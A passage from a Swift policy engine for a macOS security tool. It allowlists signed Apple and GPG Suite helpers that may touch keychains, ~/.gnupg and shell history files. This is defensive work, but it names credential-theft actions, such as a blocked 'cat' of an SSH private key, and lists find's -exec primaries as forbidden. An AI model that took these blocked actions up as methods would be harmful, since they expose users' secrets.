              actor.uid == getuid(), actor.supplyChainManager == nil, !actor.hasInjectionOrDebugAbuse,
              actor.ppid > 1, let parent = actor.ancestry.last, parent.pid == actor.ppid,
              parent.executablePath == root + "XPCServices/XProtectPluginService.xpc/Contents/MacOS/XProtectPluginService" else {
            return false
        }
        if let parentStart = parent.startTimeMicroseconds, parentStart > 0,
           let childStart = actor.startTimeMicroseconds, childStart > 0,
           parentStart > childStart {
            return false
        }
        if !actor.arguments.isEmpty {
            guard actor.arguments.count <= 2,
                  actor.arguments[0] == actor.executablePath else {
                return false
            }
            if actor.arguments.count == 2, UUID(uuidString: actor.arguments[1]) == nil {
                return false
            }
        }

        guard home.hasPrefix("/") else { return false }
        let normalizedHome = home.count > 1 && home.hasSuffix("/") ? String(home.dropLast()) : home
        let libraryPrefix = normalizedHome + "/Library/"
        let relative: Substring
        if path.hasPrefix(libraryPrefix) {
            relative = path.dropFirst(libraryPrefix.count)
        } else if vault.category == .custom, vault.allowsSystemMetadataIndexing == true {
            let normPath = normalizePath(path, homeDirectory: normalizedHome)
            let prefixes = effectiveVaultPrefixes(for: vault, homeDirectory: normalizedHome)
            guard let matchedPrefix = prefixes.first(where: { pathMatchesVaultPrefix(normPath, vaultPrefix: $0) }) else {
                return false
            }
            let tail = normPath.dropFirst(matchedPrefix.count)
            relative = tail.isEmpty ? Substring((normPath as NSString).lastPathComponent) : tail.dropFirst(tail.first == "/" ? 1 : 0)
        } else {
            return false
        }

        let parts = relative.split(separator: "/", omittingEmptySubsequences: false)
        guard !parts.isEmpty,
              parts.allSatisfy({ !$0.isEmpty && $0 != "." && $0 != ".." }) else {
            return false
        }
        let leafLower = parts.last!.lowercased()
        if xProtectDiscreteCredentialFileNames.contains(leafLower) {
            return false
        }
        let ext = (leafLower as NSString).pathExtension
        if !ext.isEmpty && xProtectDiscreteCredentialFileExtensions.contains(ext) {
            return false
        }
        return true
    }

    private static let safariHelperID = "com.apple.SafariPlatformSupport.Helper"

    private static func isSafariPlatformHelper(_ actor: ProcessInfoRecord) -> Bool {
        let id = safariHelperID
        guard verifiedLaunchdIdentifier(actor) == id, actor.arguments.count == 1 else { return false }
        let path = "/System/Library/PrivateFrameworks/SafariPlatformSupport.framework/Versions/A/"
            + "XPCServices/\(id).xpc/Contents/MacOS/\(id)"
        let cryptexPath = "/System/Volumes/Preboot/Cryptexes/OS" + path
        return (actor.executablePath == path || actor.executablePath == cryptexPath)
            && (actor.arguments[0] == path || actor.arguments[0] == cryptexPath)
    }

    static func keychainServiceIdentifier(_ actor: ProcessInfoRecord) -> String? {
        guard let id = verifiedLaunchdIdentifier(actor) else { return nil }
        switch (actor.executablePath, id) {
        case ("/usr/libexec/sharingd", "com.apple.sharingd"),
             ("/System/Library/PrivateFrameworks/TelephonyUtilities.framework/callservicesd", "com.apple.TelephonyUtilities"),
             ("/System/Library/PrivateFrameworks/AssistantServices.framework/Versions/A/Support/assistantd", "com.apple.assistantd"):
            return id
        default:
            return nil
        }
    }

    private static let defaultUserKeychainLeaves: Set<String> = [
        "login.keychain-db",
        "login.keychain-db-wal",
        "login.keychain-db-shm",
        "login.keychain-db-journal",
        "login.keychain"
    ]

    private static let defaultSystemKeychainLeaves: Set<String> = [
        "System.keychain",
        "System.keychain-db",
        "System.keychain-db-wal",
        "System.keychain-db-shm",
        "System.keychain-db-journal"
    ]

    static func isDefaultKeychainSearchListFile(_ rawPath: String, homeDirectory: String) -> Bool {
        let normHome = normalizePath(homeDirectory, homeDirectory: homeDirectory)
        guard normHome.hasPrefix("/") else { return false }
        let normPath = normalizePath(rawPath, homeDirectory: normHome)
        let userDir = normHome + "/Library/Keychains/"
        if normPath.hasPrefix(userDir) {
            let leaf = String(normPath.dropFirst(userDir.count))
            guard !leaf.isEmpty, !leaf.contains("/") else { return false }
            return defaultUserKeychainLeaves.contains(leaf) || keychainMaintenanceKind(leaf) != nil
        }
        let sysDir = "/Library/Keychains/"
        if normPath.hasPrefix(sysDir) {
            let leaf = String(normPath.dropFirst(sysDir.count))
            guard !leaf.isEmpty, !leaf.contains("/") else { return false }
            return defaultSystemKeychainLeaves.contains(leaf) || keychainMaintenanceKind(leaf) != nil
        }
        return false
    }

    private static func isKeychainMaintenanceOpen(_ actor: ProcessInfoRecord, path: String, home: String) -> Bool {
        guard actor.uid == getuid(), keychainServiceIdentifier(actor) != nil,
              home.hasPrefix("/") else { return false }
        let directory = home + "/Library/Keychains/"
        guard path.hasPrefix(directory) else { return false }
        return keychainMaintenanceKind(String(path.dropFirst(directory.count))) != nil
    }

    private static func verifiedLaunchdIdentifier(_ actor: ProcessInfoRecord) -> String? {
        let sig = actor.codeSignature
        guard actor.ppid == 1, sig.isSigned, sig.isValid, sig.isApplePlatformBinary, !sig.isAdHoc,
              !actor.hasInjectionOrDebugAbuse, actor.supplyChainManager == nil,
              let id = sig.bundleID else { return nil }
        return id
    }

    private static func isVerifiedAppleLaunchdSystemDaemon(_ actor: ProcessInfoRecord, vaultID: String) -> Bool {
        guard let id = verifiedLaunchdIdentifier(actor) else { return false }
        switch (vaultID, actor.executablePath, id) {
        case ("pm.keychain", "/usr/libexec/secd", "com.apple.secd"),
             ("pm.keychain", "/usr/sbin/securityd", "com.apple.securityd"),
             ("pm.keychain", "/usr/libexec/networkserviceproxy", "com.apple.networkserviceproxy"),
             ("pm.applenotes", "/System/Library/ExtensionKit/Extensions/AppleIDSettings.appex/Contents/MacOS/AppleIDSettings", "com.apple.systempreferences.AppleIDSettings"),
             ("system.messages", "/System/Library/PrivateFrameworks/MessagesEscrow.framework/Daemon/messagesescrowd.xpc/Contents/MacOS/messagesescrowd", "com.apple.messagesescrowd"),
             ("browser.safari", "/System/Volumes/Preboot/Cryptexes/App/usr/libexec/AuthenticationServicesAgent", "com.apple.AuthenticationServicesCore.AuthenticationServicesAgent"),
             ("browser.safari", "/System/Cryptexes/App/usr/libexec/AuthenticationServicesAgent", "com.apple.AuthenticationServicesCore.AuthenticationServicesAgent"):
            return true
        default:
            return false
        }
    }

    /// Verifies GPG Suite (`MacGPG2`) official `root:wheel` maintenance helper `/usr/local/MacGPG2/libexec/fixGpgHome`
    /// and its bounded permission/config repair commands (`chmod`, `chown`, `mkdir`, `stat` on `~/.gnupg`, and `sed`/`cp`
    /// strictly on non-secret `.conf` files such as `gpg-agent.conf`, NEVER private keys).
    public static let macGPGFixHomeScriptPath = "/usr/local/MacGPG2/libexec/fixGpgHome"

    public static func isRootOwnedImmutableHelperPath(_ path: String) -> Bool {
        let chainToVerify = [
            "/usr/local/MacGPG2",
            "/usr/local/MacGPG2/libexec",
            path
        ]
        for target in chainToVerify {
            var st = stat()
            guard lstat(target, &st) == 0 else { return false }
            let fmt = st.st_mode & S_IFMT
            guard fmt == S_IFREG || fmt == S_IFDIR else { return false } // rejects symlinks (`S_IFLNK`)
            guard st.st_uid == 0 else { return false }
            guard (st.st_mode & mode_t(0o022)) == 0 else { return false } // rejects group/world-writable
        }
        return true
    }

    public static func isVerifiedMacGPGHomeFixer(
        actor: ProcessInfoRecord,
        touchedPath: String,
        homeDirectory: String,
        verifyRootOwnedScript: (String) -> Bool = PolicyEngine.isRootOwnedImmutableHelperPath
    ) -> Bool {
        guard actor.codeSignature.isSigned,
              actor.codeSignature.isValid,
              actor.codeSignature.isApplePlatformBinary,
              !actor.codeSignature.isAdHoc,
              !actor.hasInjectionOrDebugAbuse,
              actor.supplyChainManager == nil else {
            return false
        }

        let normHome = normalizePath(homeDirectory, homeDirectory: homeDirectory)
        let gnupgRoot = "\(normHome)/.gnupg"
        let normTouched = normalizePath(touchedPath, homeDirectory: normHome)
        guard normTouched == gnupgRoot || normTouched.hasPrefix(gnupgRoot + "/") else {
            return false
        }

        // Only the directory itself is needed by the maintenance shell. Never
        // extend its script identity to reads of files inside the keyring.
        if actor.executablePath == "/bin/bash" || actor.executablePath == "/bin/sh" {
            return normTouched == gnupgRoot && actor.arguments.count == 2
                && actor.arguments.last == macGPGFixHomeScriptPath && verifyRootOwnedScript(macGPGFixHomeScriptPath)
        }

        // Case 2: Direct child maintenance utility spawned by a verified `fixGpgHome` parent
        let allowedHelperUtilities: Set<String> = [
            "/bin/chmod", "/usr/sbin/chown", "/bin/mkdir", "/usr/bin/stat", "/usr/bin/sed", "/bin/cp"
        ]
        guard allowedHelperUtilities.contains(actor.executablePath) else {
            return false
        }

        let hasVerifiedFixGpgHomeParent = actor.ancestry.contains { anc in
            guard anc.executablePath == "/bin/bash" || anc.executablePath == "/bin/sh" else {
                return false
            }
            if anc.scriptPath == macGPGFixHomeScriptPath {
                return true
            }
            if anc.pid > 1 {
                let liveArgs = ProcessInspector.argumentsOnly(for: anc.pid)
                if !liveArgs.contains("-c"),
                   liveArgs.dropFirst().first(where: { !$0.hasPrefix("-") }) == macGPGFixHomeScriptPath {
                    return true
                }
            }
            return false
        }
        guard hasVerifiedFixGpgHomeParent, verifyRootOwnedScript(macGPGFixHomeScriptPath) else {
            return false
        }

        switch actor.executablePath {
        case "/bin/chmod", "/usr/sbin/chown", "/bin/mkdir", "/usr/bin/stat":
            // Strictly require all path operands to target `~/.gnupg` (or children inside `~/.gnupg`)
            let pathArgs = actor.arguments.dropFirst().filter { arg in
                !arg.hasPrefix("-")
                    && !arg.isEmpty
                    && arg != "u+rwX,go="
                    && arg != "0700"
                    && arg != "700"
                    && arg.range(of: #"^[0-9]+(:[A-Za-z0-9_.-]+)?$"#, options: .regularExpression) == nil
                    && !arg.hasPrefix("%")
            }
            guard !pathArgs.isEmpty else { return false }
            return pathArgs.allSatisfy { raw in
                let norm = normalizePath(raw, homeDirectory: normHome)
                return norm == gnupgRoot || norm.hasPrefix(gnupgRoot + "/")
            }

        case "/usr/bin/sed":
            // `fixGpgHome` only reads/updates `gpg-agent.conf` (`*.conf`) — NEVER private keys (`private-keys-v1.d/*`, `*.key`, `secring.gpg`)
            guard normTouched.hasSuffix(".conf"),
                  !normTouched.contains("/private-keys-") else {
                return false
            }
            let confTargets = actor.arguments.dropFirst().filter { $0.contains("/.gnupg/") }
            guard !confTargets.isEmpty else { return false }
            return confTargets.allSatisfy { raw in
                let norm = normalizePath(raw, homeDirectory: normHome)
                return !Self.containsDotTraversalComponent(norm)
                    && norm.hasPrefix(gnupgRoot + "/")
                    && norm.hasSuffix(".conf")
                    && !norm.contains("/private-keys-")
            }

        case "/bin/cp":
            // `addDefaultConfig` copies `/usr/local/MacGPG2/etc/skel/.gnupg/*.conf` INTO `$GNUPGHOME/` — never copies out of `~/.gnupg`!
            let operands = actor.arguments.dropFirst().filter { !$0.hasPrefix("-") && !$0.isEmpty }
            guard operands.count == 2,
                  !actor.arguments.dropFirst().contains("--") else { return false }
            let src = operands[0]
            let dst = normalizePath(operands[1], homeDirectory: normHome)
            guard !Self.containsDotTraversalComponent(src),
                  !Self.containsDotTraversalComponent(dst),
                  !src.contains(".gnupg/") || src.hasPrefix("/usr/local/MacGPG2/etc/skel/"),
                  src.hasSuffix(".conf"),
                  (dst == gnupgRoot || (dst.hasPrefix(gnupgRoot + "/") && dst.hasSuffix(".conf"))) else {
                return false
            }
            return true

        default:
            return false
        }
    }

    /// Fast pre-check + full signature verification for macOS `/etc/zshrc_Apple_Terminal` & `/etc/bashrc_Apple_Terminal`
    /// per-tab session history management (`mkdir -p ~/.zsh_sessions`, `cp`, `mv`, `touch`, `rm`, `find`, `shlock`,
    /// and `/bin/cat ~/.zsh_sessions/<ID>.historynew >> ~/.zsh_history`).
    public static func isAppleTerminalShellSessionArchiver(
        actor: ProcessInfoRecord,
        touchedPath: String? = nil,
        homeDirectory: String
    ) -> Bool {
        guard actor.codeSignature.isSigned,
              actor.codeSignature.isValid,
              actor.codeSignature.isApplePlatformBinary,
              !actor.hasInjectionOrDebugAbuse,
              actor.supplyChainManager == nil else {
            return false
        }
        return isAppleTerminalShellSessionArchiverFast(
            pid: actor.pid,
            executablePath: actor.executablePath,
            arguments: actor.arguments,
            touchedPath: touchedPath,
            homeDirectory: homeDirectory
        )
    }

    public static func isAppleTerminalShellSessionArchiverFast(
        pid: Int32 = 0,
        executablePath: String,
        arguments: [String],
        touchedPath: String? = nil,
        homeDirectory: String
    ) -> Bool {
        let allowedSystemArchiverBinaries: Set<String> = [
            "/bin/cp", "/bin/mv", "/usr/bin/touch", "/bin/rm",
            "/bin/mkdir", "/usr/bin/find", "/usr/bin/shlock", "/bin/cat"
        ]
        guard allowedSystemArchiverBinaries.contains(executablePath) else {
            return false
        }
        // Ultra-fast zero-allocation reject (<20 ns) so `/bin/cat .ssh/id_ed25519` never allocates strings on the hot pre-freeze path
        guard arguments.dropFirst().contains(where: { $0.contains(".zsh_") || $0.contains(".bash_") }) else {
            return false
        }

        let normHome = normalizePath(homeDirectory, homeDirectory: homeDirectory)
        let sessionDirs: Set<String> = [
            "\(normHome)/.zsh_sessions",
            "\(normHome)/.bash_sessions"
        ]
        let sessionDirPrefixes = [
            "\(normHome)/.zsh_sessions/",
            "\(normHome)/.bash_sessions/"
        ]
        let sharedHistoryFiles: Set<String> = [
            "\(normHome)/.zsh_history",
            "\(normHome)/.bash_history"
        ]
        let allowedHistoryLocations = [
            "\(normHome)/.zsh_history",
            "\(normHome)/.zsh_sessions",
            "\(normHome)/.bash_history",
            "\(normHome)/.bash_sessions"
        ]

        let safeNormalizedHistoryPath: (String) -> String? = { raw in
            let norm = normalizePath(raw, homeDirectory: normHome)
            guard norm.hasPrefix("/"),
                  !norm.utf8.contains(0),
                  !containsDotTraversalComponent(norm),
                  !isSymlinkOrEscapingSessionParent(norm, normHome: normHome, sessionDirs: sessionDirs) else {
                return nil
            }
            return norm
        }

        let isSessionDirOrChild: (String) -> Bool = { raw in
            guard let norm = safeNormalizedHistoryPath(raw) else { return false }
            return sessionDirs.contains(norm) || sessionDirPrefixes.contains { norm.hasPrefix($0) }
        }

        let isStrictSessionChild: (String) -> Bool = { raw in
            guard let norm = safeNormalizedHistoryPath(raw) else { return false }
            return sessionDirPrefixes.contains { norm.hasPrefix($0) }
        }

        switch executablePath {
        case "/bin/mkdir":
            // `/etc/zshrc_Apple_Terminal`: `mkdir -m 700 -p "$SHELL_SESSION_DIR"`
            var dirOperands: [String] = []
            var idx = 1
            while idx < arguments.count {
                let arg = arguments[idx]
                if arg == "-m" {
                    idx += 2 // skip mode token (e.g. "700")
                    continue
                } else if arg.hasPrefix("-") {
                    idx += 1
                    continue
                } else if !arg.isEmpty {
                    dirOperands.append(arg)
                }
                idx += 1
            }
            guard !dirOperands.isEmpty else { return false }
            return dirOperands.allSatisfy(isSessionDirOrChild)

        case "/usr/bin/find":
            // `/etc/zshrc_Apple_Terminal`:
            // - `/usr/bin/find "$SHELL_SESSION_TIMESTAMP_FILE" -mtime -1d`
            // - `/usr/bin/find "$SHELL_SESSION_DIR" -type f -mtime +2w -print -delete`
            // Never permit `-exec` / `-execdir` / `-ok` / `-okdir` command execution!
            let forbiddenPrimaries: Set<String> = ["-exec", "-execdir", "-ok", "-okdir"]
            if arguments.contains(where: { forbiddenPrimaries.contains($0.lowercased()) }) {
                return false
            }
            let leadingFindOptions: Set<String> = ["-H", "-L", "-P", "-E", "-X", "-s", "-x", "-d"]
            var roots: [String] = []
            var idx = 1
            var hitExpression = false
            while idx < arguments.count {
                let arg = arguments[idx]
                if !hitExpression && roots.isEmpty && leadingFindOptions.contains(arg) {
                    idx += 1
                    continue
                }
                if !hitExpression && arg == "-f" && (idx + 1) < arguments.count {
                    roots.append(arguments[idx + 1])
                    idx += 2
                    continue
                }
                if arg.hasPrefix("-") || arg == "(" || arg == "!" {
                    hitExpression = true
                    break
                }
                if !arg.isEmpty {
                    roots.append(arg)
                }
                idx += 1
            }
            guard !roots.isEmpty else { return false }
            return roots.allSatisfy(isSessionDirOrChild)

        case "/usr/bin/shlock":
            // `/etc/zshrc_Apple_Terminal`: `/usr/bin/shlock -f "$expiration_lock_file" -p $$`
            var lockFiles: [String] = []
            var idx = 1
            while idx < arguments.count {
                let arg = arguments[idx]
                if arg == "-f" && (idx + 1) < arguments.count {
                    lockFiles.append(arguments[idx + 1])
                    idx += 2
                } else if arg == "-p" && (idx + 1) < arguments.count {
                    idx += 2
                } else if arg == "-u" {
                    idx += 1
                } else {
                    return false
                }
            }
            guard !lockFiles.isEmpty else { return false }
            return lockFiles.allSatisfy(isStrictSessionChild)

        case "/bin/cat":
            // `/etc/zshrc_Apple_Terminal`:
            // - `/bin/cat "$SHELL_SESSION_HISTFILE_NEW" >> "$SHELL_SESSION_HISTFILE_SHARED"`
            // - `/bin/cat "$SHELL_SESSION_HISTFILE_NEW" >> "$SHELL_SESSION_HISTFILE"`
            // Strictly require single input operand `*.historynew` inside `~/.zsh_sessions/` or `~/.bash_sessions/`,
            // AND verify stdout (`fd 1`) is redirected directly to `~/.zsh_history`, `~/.bash_history`, or `~/.zsh_sessions/*.history`
            // so `cat ~/.zsh_sessions/*.historynew` to a terminal, pipe, socket, or `/tmp` file remains 100% blocked!
            guard !arguments.dropFirst().contains("--"),
                  !arguments.dropFirst().contains(where: { $0.hasPrefix("-") && $0.contains("/") }) else {
                return false
            }
            let operands = arguments.dropFirst().filter { !$0.hasPrefix("-") && !$0.isEmpty }
            guard operands.count == 1,
                  let normSrc = safeNormalizedHistoryPath(operands[0]),
                  normSrc.hasSuffix(".historynew"),
                  sessionDirPrefixes.contains(where: { normSrc.hasPrefix($0) }) else {
                return false
            }

            let isValidCatHistoryDestination: (String) -> Bool = { rawDest in
                guard let normDest = safeNormalizedHistoryPath(rawDest) else { return false }
                if sharedHistoryFiles.contains(normDest) {
                    return true
                }
                return normDest.hasSuffix(".history") && sessionDirPrefixes.contains { normDest.hasPrefix($0) }
            }

            if pid > 1 {
                if let stdoutPath = ProcessInspector.fileDescriptorPath(pid: pid, fd: STDOUT_FILENO) {
                    return isValidCatHistoryDestination(stdoutPath)
                }
                // If process is live (`kill(pid, 0) == 0`) and fd 1 is not a history vnode (e.g. pipe/socket), block it!
                if kill(pid, 0) == 0 || errno != ESRCH {
                    return false
                }
            }

            // Fallback when evaluating a post-exit/synthetic VNode event whose touchedPath IS the destination history file
            if let touched = touchedPath, !touched.isEmpty {
                return isValidCatHistoryDestination(touched)
            }
            return false

        default:
            // `/bin/cp`, `/bin/mv`, `/usr/bin/touch`, `/bin/rm`
            guard !arguments.dropFirst().contains("--"),
                  !arguments.dropFirst().contains(where: { $0.hasPrefix("-") && $0.contains("/") }) else {
                return false
            }
            let pathArgs = arguments.dropFirst().filter { !$0.hasPrefix("-") && !$0.isEmpty }
            guard !pathArgs.isEmpty else { return false }

            var normalizedOperands: [String] = []
            normalizedOperands.reserveCapacity(pathArgs.count)
            for rawOperand in pathArgs {
                guard let normOp = safeNormalizedHistoryPath(rawOperand) else {
                    return false
                }
                let insideHistory = allowedHistoryLocations.contains { loc in
                    normOp == loc || normOp.hasPrefix(loc + "/")
                }
                if !insideHistory {
                    return false
                }
                normalizedOperands.append(normOp)
            }

            if executablePath == "/bin/cp" || executablePath == "/bin/mv" {
                guard normalizedOperands.count == 2 else { return false }
                return normalizedOperands.contains { norm in
                    sessionDirPrefixes.contains { norm.hasPrefix($0) }
                }
            }

            return normalizedOperands.allSatisfy { norm in
                sessionDirPrefixes.contains { norm.hasPrefix($0) }
            }
        }
    }

    private static func containsDotTraversalComponent(_ path: String) -> Bool {
        for comp in path.split(separator: "/", omittingEmptySubsequences: true) {
            if comp == "." || comp == ".." {
                return true
            }
        }
        return false
    }

    /// Check every existing component below the home directory, including the leaf.
    /// A new session file may be absent, but its existing parents must be real directories.
    private static func isSymlinkOrEscapingSessionParent(
        _ normPath: String,
        normHome: String,
        sessionDirs: Set<String>
    ) -> Bool {
        guard normPath.hasPrefix(normHome + "/") else { return true }
        let components = normPath.dropFirst(normHome.count + 1).split(separator: "/")
        guard let first = components.first else { return true }
        if components.count > 1 && !sessionDirs.contains(normHome + "/" + first) { return true }
        var path = normHome
        for (index, component) in components.enumerated() {
            path += "/" + component
            var info = stat()
            guard lstat(path, &info) == 0 else { return errno != ENOENT }
            let type = info.st_mode & S_IFMT
            if type == S_IFLNK || (index + 1 < components.count && type != S_IFDIR) { return true }
        }
        return false
    }
}
